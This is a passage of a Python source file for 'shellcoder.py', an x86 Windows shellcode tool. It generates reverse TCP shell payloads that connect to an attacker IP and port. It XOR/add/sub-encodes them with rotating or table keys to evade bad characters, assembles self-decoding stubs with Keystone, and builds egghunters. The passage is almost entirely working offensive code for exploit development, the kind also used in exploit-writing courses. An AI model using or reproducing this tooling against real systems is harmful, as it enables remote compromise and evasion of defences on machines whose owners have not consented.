            "    push esi;\n"
            "    push esi;\n"
            "    pop edi;\n"
            f"    sub esi, {dh};\n"
            f"    sub edi, {dh};\n"
            f"    {advance}\n"
            f"    {ctr}\n"
            "decode_loop:\n"
            f"    mov al, [edi+{dh}];\n"
            f"    xor [esi+{dh}], al;\n"
            "    inc esi;\n"
            "    inc edi;\n"
            "    loop decode_loop;\n"
            "    pop esi;\n"
            "    jmp esi;\n"
            f"    {padding}\n"
            "call_stub:\n"
            "    call decoder;\n"
        )

        try:
            encoding, _ = engine.asm(asm)
        except ks.KsError as e:
            last_error = e
            continue

        stub = bytearray(encoding)
        if not bad_hits(stub, bad_set):
            if verbose:
                print(f"\n[*] Table XOR stub ASM:\n{asm}")
            return stub, asm

    if last_error:
        print(f"[!] Table XOR stub assembly failed: {last_error}")
    else:
        print("[!] Cannot build a bad-char-safe Table XOR stub.")
    sys.exit(1)


def build_rotating_table_stub(keys, payload_len, bad_set, verbose=False):
    """Decoder stub for rotating XOR key table: [stub][encoded payload][key bytes]."""
    key_len = len(keys)
    if not 1 <= key_len <= 0xFF:
        raise ValueError("Rotating key table length must fit in one byte")
    if key_len in bad_set:
        raise ValueError("Rotating key table length byte is bad")
    full_blocks = payload_len // key_len
    remainder = payload_len % key_len
    if full_blocks == 0 or full_blocks > 0xFF:
        raise ValueError("Rotating key table decoder requires 1..255 full key blocks")

    disp = _safe_mem_disp(bad_set)
    if disp is None:
        raise ValueError("Cannot build a safe rotating table decoder with these bad chars")

    dh = hex(disp)
    key_ctr = _counter_asm(key_len, bad_set)
    block_ctr = _set_reg8_asm("dl", full_blocks, bad_set)
    rem_part = ""
    if remainder:
        rem_ctr = _counter_asm(remainder, bad_set)
        rem_part = (
            f"    {rem_ctr}\n"
            "rem_loop:\n"
            f"    mov al, [edi+{dh}];\n"
            f"    xor [esi+{dh}], al;\n"
            "    inc esi;\n"
            "    inc edi;\n"
            "    loop rem_loop;\n"
        )
    advance = _add_edi_asm(payload_len, bad_set)
    asm = (
        "    jmp call_stub;\n"
        "decoder:\n"
        "    pop esi;\n"
        "    push esi;\n"
        "    push esi;\n"
        "    pop edi;\n"
        f"    sub esi, {dh};\n"
        f"    sub edi, {dh};\n"
        f"    {advance}\n"
        "    push edi;\n"
        "    pop ebp;\n"
        f"    {block_ctr}\n"
        "outer_loop:\n"
        f"    {key_ctr}\n"
        "decode_loop:\n"
        f"    mov al, [edi+{dh}];\n"
        f"    xor [esi+{dh}], al;\n"
        "    inc esi;\n"
        "    inc edi;\n"
        "    loop decode_loop;\n"
        "    push ebp;\n"
        "    pop edi;\n"
        "    dec dl;\n"
        "    jnz outer_loop;\n"
        f"{rem_part}"
        "    pop esi;\n"
        "    jmp esi;\n"
        "call_stub:\n"
        "    call decoder;\n"
    )

    if verbose:
        print(f"\n[*] Rotating table XOR stub ASM (key_len={key_len}):\n{asm}")

    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)
    try:
        encoding, _ = engine.asm(asm)
    except ks.KsError as e:
        print(f"[!] Rotating table stub assembly failed: {e}")
        print(f"[*] ASM:\n{asm}")
        sys.exit(1)

    return bytearray(encoding), asm


def build_rotating_stub(keys, payload_len, bad_set, verbose=False):
    """Decoder stub for 4-byte rotating XOR."""
    if len(keys) != 4:
        raise ValueError("Rotating stub requires exactly 4 key bytes")

    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)
    disp = _safe_mem_disp(bad_set)
    if disp is not None:
        full_blocks = payload_len // len(keys)
        remainder = payload_len % len(keys)
        if 1 <= full_blocks <= 0xFF:
            dh = hex(disp)
            ctr = _counter_asm(full_blocks, bad_set)
            key_dword = keys[0] | (keys[1] << 8) | (keys[2] << 16) | (keys[3] << 24)
            advance = "sub esi, -0x4;"
            if bad_hits(bytearray([0x83, 0xee, 0xfc]), bad_set):
                advance = "inc esi; inc esi; inc esi; inc esi;"
            rem_body = "".join(
                f"    xor byte ptr [esi+{dh}], {hex(keys[i])};\n"
                "    inc esi;\n"
                for i in range(remainder)
            )
            asm = (
                "    jmp call_stub;\n"
                "decoder:\n"
                "    pop esi;\n"
                "    push esi;\n"
                f"    sub esi, {dh};\n"
                f"    {ctr}\n"
                "decode_loop:\n"
                f"    xor dword ptr [esi+{dh}], {hex(key_dword)};\n"
                f"    {advance}\n"
                "    loop decode_loop;\n"
                f"{rem_body}"
                "    pop esi;\n"
                "    jmp esi;\n"
                "call_stub:\n"
                "    call decoder;\n"
            )

            for pad_count in range(0, 128):
                padding = " ".join("inc eax;" for _ in range(pad_count))
                asm_try = asm.replace("call_stub:\n", f"    {padding}\ncall_stub:\n", 1)
                try:
                    encoding, _ = engine.asm(asm_try)
                except ks.KsError:
                    continue

                stub = bytearray(encoding)
                if not bad_hits(stub, bad_set):
                    if verbose:
                        print(f"\n[*] DWORD rotating XOR stub ASM (keys={[hex(k) for k in keys]}):\n{asm_try}")
                    return stub, asm_try

            body = "".join(
                f"    xor byte ptr [esi+{dh}], {hex(k)};\n"
                "    inc esi;\n"
                for k in keys
            )
            rem_body = "".join(
                f"    xor byte ptr [esi+{dh}], {hex(keys[i])};\n"
                "    inc esi;\n"
                for i in range(remainder)
            )
            asm = (
                "    jmp call_stub;\n"
                "decoder:\n"
                "    pop esi;\n"
                "    push esi;\n"
                f"    sub esi, {dh};\n"
                f"    {ctr}\n"
                "decode_loop:\n"
                f"{body}"
                "    loop decode_loop;\n"
                f"{rem_body}"
                "    pop esi;\n"
                "    jmp esi;\n"
                "call_stub:\n"
                "    call decoder;\n"
            )

            for pad_count in range(0, 128):
                padding = " ".join("inc eax;" for _ in range(pad_count))
                asm_try = asm.replace("call_stub:\n", f"    {padding}\ncall_stub:\n", 1)
                try:
                    encoding, _ = engine.asm(asm_try)
                except ks.KsError:
                    continue

                stub = bytearray(encoding)
                if not bad_hits(stub, bad_set):
                    if verbose:
                        print(f"\n[*] Unrolled rotating XOR stub ASM (keys={[hex(k) for k in keys]}):\n{asm_try}")
                    return stub, asm_try

    key_dword = keys[0] | (keys[1] << 8) | (keys[2] << 16) | (keys[3] << 24)
    ctr = _counter_asm(payload_len, bad_set)

    # ror ebx, 8  ->  C1 CB 08  (0x08 bad) -- replace with 8 x ror ebx, 1
    ror8 = ("ror ebx, 1; ror ebx, 1; ror ebx, 1; ror ebx, 1;"
            "ror ebx, 1; ror ebx, 1; ror ebx, 1; ror ebx, 1;") \
           if 0x08 in bad_set else "ror ebx, 8;"

    # mov al, [esi]  ->  8A 06  (0x06 bad) -- use [esi+disp] and adjust base
    if 0x06 in bad_set:
        disp = _safe_mem_disp(bad_set)
        if disp is None:
            raise ValueError("Cannot find safe disp byte -- bad_set covers all 255 values")
        dh = hex(disp)
        asm = (
            "    jmp call_stub;\n"
            "decoder:\n"
            "    pop esi;\n"
            "    push esi;\n"
            f"    sub esi, {dh};\n"
            f"    {ctr}\n"
            f"    mov ebx, {hex(key_dword)};\n"
            "decode_loop:\n"
            f"    mov al, [esi+{dh}];\n"
            "    xor al, bl;\n"
            f"    mov [esi+{dh}], al;\n"
            f"    {ror8}\n"
            "    inc esi;\n"
            "    loop decode_loop;\n"
            "    pop esi;\n"
            "    jmp esi;\n"
            "call_stub:\n"
            "    call decoder;\n"
        )
    else:
        asm = (
            "    jmp call_stub;\n"
            "decoder:\n"
            "    pop esi;\n"
            "    push esi;\n"
            f"    {ctr}\n"
            f"    mov ebx, {hex(key_dword)};\n"
            "decode_loop:\n"
            "    mov al, [esi];\n"
            "    xor al, bl;\n"
            "    mov [esi], al;\n"
            f"    {ror8}\n"
            "    inc esi;\n"
            "    loop decode_loop;\n"
            "    pop esi;\n"
            "    jmp esi;\n"
            "call_stub:\n"
            "    call decoder;\n"
        )

    last_error = None
    for pad_count in range(0, 128):
        padding = " ".join("inc eax;" for _ in range(pad_count))
        asm_try = asm.replace("call_stub:\n", f"    {padding}\ncall_stub:\n", 1)
        try:
            encoding, _ = engine.asm(asm_try)
        except ks.KsError as e:
            last_error = e
            continue

        stub = bytearray(encoding)
        if not bad_hits(stub, bad_set):
            if verbose:
                print(f"\n[*] Rotating XOR stub ASM (keys={[hex(k) for k in keys]}):\n{asm_try}")
            return stub, asm_try

    if last_error:
        print(f"[!] Rotating stub assembly failed: {last_error}")
    else:
        print("[!] Cannot build a bad-char-safe rotating XOR stub.")
    sys.exit(1)


def build_fnstenv_rotating_stub(keys, payload_len, bad_set, verbose=False):
    """Tiny decoder for 4-byte rotating XOR using fnstenv to get EIP."""
    if len(keys) != 4:
        raise ValueError("fnstenv rotating stub requires exactly 4 key bytes")

    full_blocks = payload_len // len(keys)
    remainder = payload_len % len(keys)
    if not 1 <= full_blocks <= 0xFF:
        raise ValueError("fnstenv rotating stub requires 1..255 full key blocks")

    key_dword = keys[0] | (keys[1] << 8) | (keys[2] << 16) | (keys[3] << 24)
    ctr = _counter_asm(full_blocks, bad_set)
    advance = "sub esi, -0x4;"
    if bad_hits(bytearray([0x83, 0xee, 0xfc]), bad_set):
        advance = "inc esi; inc esi; inc esi; inc esi;"
    rem_body = "".join(
        f"    xor byte ptr [esi], {hex(keys[i])};\n"
        "    inc esi;\n"
        for i in range(remainder)
    )

    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)
    for stub_len in range(1, 128):
        asm = (
            "    fldz;\n"
            "    push esp;\n"
            "    pop ebp;\n"
            "    fnstenv [ebp-0xc];\n"
            "    pop esi;\n"
            f"    sub esi, -{hex(stub_len)};\n"
            "    push esi;\n"
            f"    {ctr}\n"
            "decode_loop:\n"
            f"    xor dword ptr [esi], {hex(key_dword)};\n"
            f"    {advance}\n"
            "    loop decode_loop;\n"
            f"{rem_body}"
            "    pop esi;\n"
            "    jmp esi;\n"
        )
        try:
            encoding, _ = engine.asm(asm)
        except ks.KsError:
            continue

        stub = bytearray(encoding)
        if len(stub) == stub_len and not bad_hits(stub, bad_set):
            if verbose:
                print(f"\n[*] Tiny fnstenv rotating XOR stub ASM (keys={[hex(k) for k in keys]}):\n{asm}")
            return stub, asm

    raise ValueError("Cannot build a bad-char-safe fnstenv rotating XOR stub")


# ============================================================
#  Decoder stub (x86 32-bit, call/pop technique)
# ============================================================

def _counter_asm(n, bad_set):
    """Build ASM to set ECX = n without bytes from bad_set."""
    if n <= 0xFF:
        if n not in bad_set:
            return f"xor ecx, ecx; mov cl, {hex(n)};"
        alt = (n + 1) & 0xFF
        if alt and alt not in bad_set:
            return f"xor ecx, ecx; mov cl, {hex(alt)}; dec ecx;"
        alt = (n - 1) & 0xFF
        if alt and alt not in bad_set:
            return f"xor ecx, ecx; mov cl, {hex(alt)}; inc ecx;"
        for a in range(1, 256):
            b = a ^ n
            if 0 < b < 256 and a not in bad_set and b not in bad_set:
                return f"xor ecx, ecx; mov cl, {hex(a)}; xor cl, {hex(b)};"
        return f"xor ecx, ecx; mov cl, {hex(n)};"

    hi, lo = (n >> 8) & 0xFF, n & 0xFF
    parts = ["xor ecx, ecx;"]
    if hi:
        if hi not in bad_set:
            parts.append(f"mov ch, {hex(hi)};")
        else:
            for a in range(1, 256):
                b = a ^ hi
                if 0 < b < 256 and a not in bad_set and b not in bad_set:
                    parts.append(f"mov ch, {hex(a)}; xor ch, {hex(b)};")
                    break
    if lo:
        if lo not in bad_set:
            parts.append(f"mov cl, {hex(lo)};")
        else:
            alt = (lo + 1) & 0xFF
            if alt and alt not in bad_set:
                parts.append(f"mov cl, {hex(alt)}; dec ecx;")
            else:
                for a in range(1, 256):
                    b = a ^ lo
                    if 0 < b < 256 and a not in bad_set and b not in bad_set:
                        parts.append(f"mov cl, {hex(a)}; xor cl, {hex(b)};")
                        break
    return " ".join(parts)


def build_stub(method, key, payload_len, bad_set, verbose=False):
    """Assemble the x86 32-bit decoder stub (call/pop technique)."""
    ctr = _counter_asm(payload_len, bad_set)
    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)

    def clean_op(candidates):
        for op in candidates:
            try:
                encoding, _ = engine.asm("decode_loop: " + op)
            except ks.KsError:
                continue
            if not bad_hits(bytearray(encoding), bad_set):
                return op
        return candidates[-1]

    # mov al, [esi] -> 8A 06 (0x06 bad) -- use [esi+disp] and adjust base
    if 0x06 in bad_set:
        disp = _safe_mem_disp(bad_set)
        if disp is None:
            raise ValueError("Cannot find safe disp byte -- bad_set covers all 255 values")
        dh = hex(disp)
        kh = f"0x{key:02x}"
        ops = {
            "xor": [
                f"xor byte ptr [esi+{dh}], {kh}",
                f"mov al, [esi+{dh}]; xor al, {kh}; mov [esi+{dh}], al",
            ],
            "add": [
                f"sub byte ptr [esi+{dh}], {kh}",
                f"mov al, [esi+{dh}]; sub al, {kh}; mov [esi+{dh}], al",
            ],
            "sub": [
                f"add byte ptr [esi+{dh}], {kh}",
                f"mov al, [esi+{dh}]; add al, {kh}; mov [esi+{dh}], al",
            ],
        }
        decode_op = clean_op(ops[method])
        asm = (
            "    jmp call_stub;\n"
            "decoder:\n"
            "    pop esi;\n"
            "    push esi;\n"
            f"    sub esi, {dh};\n"
            f"    {ctr}\n"
            "decode_loop:\n"
            f"    {decode_op};\n"
            "    inc esi;\n"
            "    loop decode_loop;\n"
            "    pop esi;\n"
            "    jmp esi;\n"
            "call_stub:\n"
            "    call decoder;\n"
        )
    else:
        ops = {
            "xor": [
                f"xor byte ptr [esi], 0x{key:02x}",
                f"mov al, [esi]; xor al, 0x{key:02x}; mov [esi], al",
            ],
            "add": [
                f"sub byte ptr [esi], 0x{key:02x}",
                f"mov al, [esi]; sub al, 0x{key:02x}; mov [esi], al",
            ],
            "sub": [
                f"add byte ptr [esi], 0x{key:02x}",
                f"mov al, [esi]; add al, 0x{key:02x}; mov [esi], al",
            ],
        }
        decode_op = clean_op(ops[method])
        asm = (
            "    jmp call_stub;\n"
            "decoder:\n"
            "    pop esi;\n"
            "    push esi;\n"
            f"    {ctr}\n"
            "decode_loop:\n"
            f"    {decode_op};\n"
            "    inc esi;\n"
            "    loop decode_loop;\n"
            "    pop esi;\n"
            "    jmp esi;\n"
            "call_stub:\n"
            "    call decoder;\n"
        )

    if verbose:
        print(f"\n[*] Decoder stub ASM:\n{asm}")

    try:
        encoding, _ = engine.asm(asm)
    except ks.KsError as e:
        print(f"[!] Stub assembly failed: {e}")
        print(f"[*] ASM:\n{asm}")
        sys.exit(1)

    return bytearray(encoding), asm


# ============================================================
#  Commands
# ============================================================

def _save(path, data):
    if path:
        with open(path, "wb") as fh:
            fh.write(data)
        print(f"\n[+] Saved to: {path}")


def cmd_encode(args, bad_set):
    raw = get_raw_shellcode(args)

    method = args.method
    if method not in SCHEME:
        print(f"[!] Unknown method. Choose: {list(SCHEME)}")
        sys.exit(1)

    raw_bad = bad_hits(raw, bad_set)
    if raw_bad:
        print(f"[*] Raw shellcode has {len(raw_bad)} bad char(s) - encoding will remove them.")
    else:
        print(f"[*] Raw shellcode is clean (encoding applied for the stub).")

    rotating_keys = None
    rotating_table_keys = None
    table_keys = None
    key, encoded = find_key(raw, bad_set, method, args.key)

    if key is None:
        if args.key is not None:
            print(f"[!] Key 0x{args.key:02x} produces bad chars.")
            sys.exit(1)
        print(f"[*] Single-byte {method.upper()} failed ({len(bad_set)} bad chars too restrictive).")
        print(f"[*] Auto-fallback: rotating XOR with 4-byte key...")
        rotating_keys = find_rotating_key(raw, bad_set, key_size=4)
        if rotating_keys is None:
            print(f"[*] Rotating XOR failed - trying variable rotating key table...")
            rotating_table_keys, encoded = find_best_rotating_key(raw, bad_set)
            if rotating_table_keys is None:
                print(f"[*] Variable rotating key table failed - trying table XOR fallback...")
                table_keys, encoded = find_table_xor(raw, bad_set)
                if table_keys is None:
                    print(f"[!] Table XOR also failed. Bad char set is too restrictive.")
                    sys.exit(1)
        else:
            encoded = rotating_xor_apply(raw, rotating_keys)

    if rotating_table_keys is not None:
        print(f"\n[+] Method          : ROTATING TABLE XOR")
        print(f"[+] Key table       : {len(rotating_table_keys)} bytes")
    elif table_keys is not None:
        print(f"\n[+] Method          : TABLE XOR (one clean key byte per payload byte)")
        print(f"[+] Key table       : {len(table_keys)} bytes")
    elif rotating_keys:
        print(f"\n[+] Method          : ROTATING XOR (4-byte key, auto-fallback)")
        print(f"[+] Key             : [{', '.join(hex(k) for k in rotating_keys)}]")
    else:
        print(f"\n[+] Method          : {method.upper()}")
        print(f"[+] Key             : 0x{key:02x}")
    print(f"[+] Raw length      : {len(raw)} bytes")
    print(f"[+] Encoded length  : {len(encoded)} bytes")

    if rotating_table_keys is not None:
        stub_bytes, stub_asm = build_rotating_table_stub(
            rotating_table_keys, len(encoded), bad_set, args.verbose)
    elif table_keys is not None:
        stub_bytes, stub_asm = build_table_xor_stub(
            len(encoded), bad_set, args.verbose)
    elif rotating_keys:
        stub_bytes, stub_asm = build_rotating_stub(
            rotating_keys, len(encoded), bad_set, args.verbose)
    else:
        stub_bytes, stub_asm = build_stub(
            method, key, len(encoded), bad_set, args.verbose)

    stub_bad = bad_hits(stub_bytes, bad_set)

    if report_hits("decoder stub", stub_bad):
        print(f"\n[*] Stub ASM:\n{stub_asm}")
        print("[!] Try a different -m / -k. Refusing to emit a payload with bad chars in the decoder stub.")
        sys.exit(1)
    else:
        print(f"[+] Decoder stub    : {len(stub_bytes)} bytes (clean)")

    final = stub_bytes + encoded
    if rotating_table_keys is not None:
        final += bytearray(rotating_table_keys)
    if table_keys is not None:
        final += table_keys
    if not stub_bad:
        final_bad = bad_hits(final, bad_set)
        if final_bad:
            report_hits("final payload", final_bad)
            sys.exit(1)
        print(f"[+] Final payload   : {len(final)} bytes  *** ALL CLEAN [OK] ***")

    emit("Final payload (stub + encoded shellcode)", final, args.format)
    emit("Decoder stub only", stub_bytes, args.format)
    emit("Encoded shellcode only", encoded, args.format)
    if rotating_table_keys is not None:
        emit("Rotating table XOR key bytes only", bytearray(rotating_table_keys), args.format)
    if table_keys is not None:
        emit("Table XOR key bytes only", table_keys, args.format)
    _save(args.store, final)


def cmd_decode(args, bad_set):
    if not args.file and not args.input:
        print("[!] Provide encoded shellcode via -f or -i")
        sys.exit(1)

    if args.file:
        with open(args.file, "rb") as fh:
            raw = bytearray(fh.read())
    else:
        pairs = re.findall(r"[0-9a-fA-F]{2}", args.input)
        raw = bytearray(int(h, 16) for h in pairs)

    if args.key is None:
        print("[!] --key (-k) is required for decode")
        sys.exit(1)

    decode_fn = SCHEME[args.method][1]
    decoded = decode_fn(raw, args.key)

    print(f"\n[+] Method  : {args.method.upper()}")
    print(f"[+] Key     : 0x{args.key:02x}")
    print(f"[+] Input   : {len(raw)} bytes")
    print(f"[+] Decoded : {len(decoded)} bytes")

    hits = bad_hits(decoded, bad_set)
    if report_hits("decoded output", hits):
        print("[!] Decoded output contains bad chars. That can be normal: the bad-char guarantee applies to the encoded payload before runtime decoding.")
    else:
        print("[+] Decoded output: clean")

    emit("Decoded shellcode", decoded, args.format)
    _save(args.store, decoded)


# ============================================================
#  CLI
# ============================================================

def hex_int(x):
    return int(x.strip().lower().replace("0x", ""), 16)


def build_parser():
    p = argparse.ArgumentParser(
        prog="shellcoder.py",
        description="x86 Windows shellcode generator + encoder (bad chars checked in stub AND payload)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    subs = p.add_subparsers(dest="command", required=True)

    def reverse_source(sp):
        src = sp.add_argument_group("reverse TCP shell")
        src.add_argument("-l", "--lhost", metavar="IP", required=True,
                         help="Attacker IP")
        src.add_argument("-p", "--lport", metavar="PORT", default="4444",
                         help="Listening port (default: 4444)")

    def common(sp):
        sp.add_argument("-b", "--bad-chars", nargs="+", default=["00"], metavar="HH",
                        help=("Bad chars as hex bytes or inclusive ranges (default: 00). "
                              "Ex: -b 00 0a 0d  or  -b 0x00-0x2f"))
        sp.add_argument("--format", choices=["python", "c", "hex", "raw"],
                        default="python", help="Output format (default: python)")
        sp.add_argument("-s", "--store", metavar="FILE",
                        help="Save final output as binary file")
        sp.add_argument("-v", "--verbose", action="store_true",
                        help="Print decoder stub ASM source")

    # encode
    enc = subs.add_parser("encode",
                           help="Generate reverse TCP shellcode, encode it, produce x86 decoder stub")
    reverse_source(enc)
    common(enc)
    enc.add_argument("-m", "--method", choices=["xor", "add", "sub"], default="xor",
                     help="Encoding method (default: xor)")
    enc.add_argument("-k", "--key", type=hex_int, metavar="HH",
                     help="Encoding key hex without prefix (e.g. 3b). Auto-detected if omitted.")
    # decode
    dec = subs.add_parser("decode",
                           help="Reverse-decode an encoded payload (verification)")
    common(dec)
    dec.add_argument("-f", "--file", metavar="FILE", help="Binary file with encoded payload")
    dec.add_argument("-i", "--input", metavar="HEX", help="Encoded payload as hex string")
    dec.add_argument("-m", "--method", choices=["xor", "add", "sub"], default="xor",
                     help="Method used during encoding (default: xor)")
    dec.add_argument("-k", "--key", type=hex_int, metavar="HH", required=True,
                     help="Key used during encoding (hex without prefix, e.g. 0f)")

    # egghunter
    egg = subs.add_parser("egghunter",
                           help="Generate x86 egghunter (dynamic ~80 B | int2e ~35 B | seh ~67 B)")
    common(egg)
    egg.add_argument("--egg", metavar="TAG", default="w00t",
                     help="4-char ASCII egg tag (default: w00t). Placed TWICE before shellcode.")
    egg.add_argument("--method", choices=["dynamic", "int2e", "seh"], default="dynamic",
                     help=("dynamic (default): PEB-walks ntdll to resolve syscall at runtime, any Windows, ~80 bytes.  "
                           "int2e: ~35 bytes, use --syscall to set the correct number for the target.  "
                           "seh: SEH exception handler, any x86 Windows incl. WOW64, ~67 bytes."))
    egg.add_argument("--syscall", type=hex_int, metavar="HH", default=0x02, dest="syscall_num",
                     help="Syscall number for int2e (get it with: u ntdll!NtAccessCheckAndAuditAlarm in WinDbg). Default: 0x02 (XP)")
    egg.add_argument("--encode", action="store_true",
                     help="XOR-encode the egghunter itself to remove bad bytes (adds a decoder stub)")
    egg.add_argument("--encode-method", "--encoded-method", choices=["xor", "add", "sub"], default="xor",
                     dest="encode_method",
                     help="Encoding method for the egghunter stub (default: xor). --encoded-method is accepted as an alias.")
    egg.add_argument("--encode-key", type=hex_int, metavar="HH", default=None,
                     dest="encode_key",
                     help="Force a specific XOR key (hex, no prefix). Auto-detected if omitted.")
    egg.add_argument("--tiny", action="store_true",
                     help="Use a smaller fnstenv decoder for encoded egghunters (less conservative than call/pop).")

    return p


def main():
    args = build_parser().parse_args()
    try:
        bad_set = parse_bad_chars(args.bad_chars)
    except ValueError as e:
        print(f"[!] Invalid bad chars: {e}")
        sys.exit(1)

    print(f"[*] Bad chars : {', '.join(f'0x{b:02x}' for b in sorted(bad_set))}")
    print(f"[*] Command   : {args.command}")

    dispatch = {
        "encode":    cmd_encode,
        "decode":    cmd_decode,
        "egghunter": cmd_egghunter,
    }
    dispatch[args.command](args, bad_set)


if __name__ == "__main__":
    main()
